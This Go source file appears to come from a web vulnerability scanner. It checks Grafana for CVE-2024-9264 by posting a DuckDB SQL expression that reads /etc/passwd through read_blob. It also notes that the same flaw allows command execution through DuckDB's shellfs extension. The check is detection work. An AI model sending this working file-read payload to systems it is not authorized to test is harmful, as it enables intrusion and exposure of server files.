package apps

import (
	"bytes"
	"context"
	"encoding/json"
	"net/http"
	"net/url"
	"regexp"

	"github.com/adcaudill/yawast2/internal/engine"
	"github.com/adcaudill/yawast2/pkg/finding"
)

func init() { engine.Register(GrafanaSQL{}) }

const ruleGrafanaSQL = "app.grafana.cve-2024-9264"

// grafanaPasswd is /etc/passwd's root entry inside the answer's JSON, where
// DuckDB writes the blob's newlines as \x0A (escaped again by the JSON).
var grafanaPasswd = regexp.MustCompile(`root:[^:"\\\n]*:0:0:[^:"\\\n]*:[^:"\\\n]*:[^:"\\\n]*`)

// GrafanaSQL checks Grafana for CVE-2024-9264 (11.0.0 to 11.0.5, 11.1.0 to
// 11.1.6, 11.2.0 to 11.2.1, where DuckDB is on the PATH): SQL expressions
// hand the query to DuckDB as written, so any user who may query (a
// Viewer) reads the server's files (read_blob) and runs commands
// (DuckDB's shellfs extension).
//
// It posts /api/ds/query a SQL expression, SELECT content FROM
// read_blob('/etc/passwd'): the file's root line in the answer is the
// finding. It needs the scan's credentials (--login, or a header or
// cookie given): without them Grafana answers 401, and the check notes
// it. A read.
type GrafanaSQL struct{}

func (GrafanaSQL) Meta() engine.Meta {
	return engine.Meta{
		ID:   "apps.grafana-sql",
		Name: "Grafana SQL expressions run DuckDB (CVE-2024-9264)",
		Description: "On Grafana, with the scan's credentials, posts a SQL expression reading /etc/passwd with DuckDB's " +
			"read_blob: the file in the answer means any Viewer reads files and runs commands on the server.",
		Phase:         engine.PhaseActive,
		Intrusiveness: engine.Safe,
		Tags:          []string{"apps", "grafana", "go", "rce", "lfi"},
		Rules:         []string{ruleGrafanaSQL},
	}
}

func (GrafanaSQL) Run(ctx context.Context, env *engine.Env) error {
	base := grafanaBase(ctx, env)
	if base == nil {
		return nil
	}
	const expr = "SELECT content FROM read_blob('/etc/passwd')"
	body, _ := json.Marshal(map[string]any{"queries": []any{map[string]any{"refId": "A",
		"datasource": map[string]string{"type": "__expr__", "uid": "__expr__", "name": "Expression"},
		"type":       "sql", "expression": expr}}, "from": "1", "to": "2"})
	endpoint := base.ResolveReference(&url.URL{Path: "api/ds/query", RawQuery: "ds_type=__expr__&expression=true&requestId=Q100"}).String()
	req, err := http.NewRequestWithContext(ctx, http.MethodPost, endpoint, bytes.NewReader(body))
	if err != nil {
		return nil
	}
	req.Header.Set("Content-Type", "application/json")
	req.Header.Set("Accept", "application/json")
	ex, err := env.HTTP.Do(req)
	if err != nil {
		return nil
	}
	if ex.Response.StatusCode == http.StatusUnauthorized {
		env.Note("Grafana's SQL expressions (CVE-2024-9264) need a signed-in user: give the scan credentials (--login-user, or a header or cookie) to test them")
		return nil
	}
	m := grafanaPasswd.Find(ex.Body)
	if m == nil {
		return nil
	}
	ev := ex.Evidence()
	ev.Payload = expr
	ev.Highlight = string(m)
	ev.Data = map[string]string{"shown": "a SQL expression, run by DuckDB as written, read /etc/passwd with read_blob: any user " +
		"who may query reads the server's files, and runs commands through DuckDB's extensions"}
	env.Emit(finding.Finding{RuleID: ruleGrafanaSQL, Confidence: finding.ConfidenceCertain,
		Location: finding.Location{URL: endpoint, Method: http.MethodPost, Parameter: "queries[0].expression", ParameterIn: "body"},
		Evidence: ev})
	return nil
}
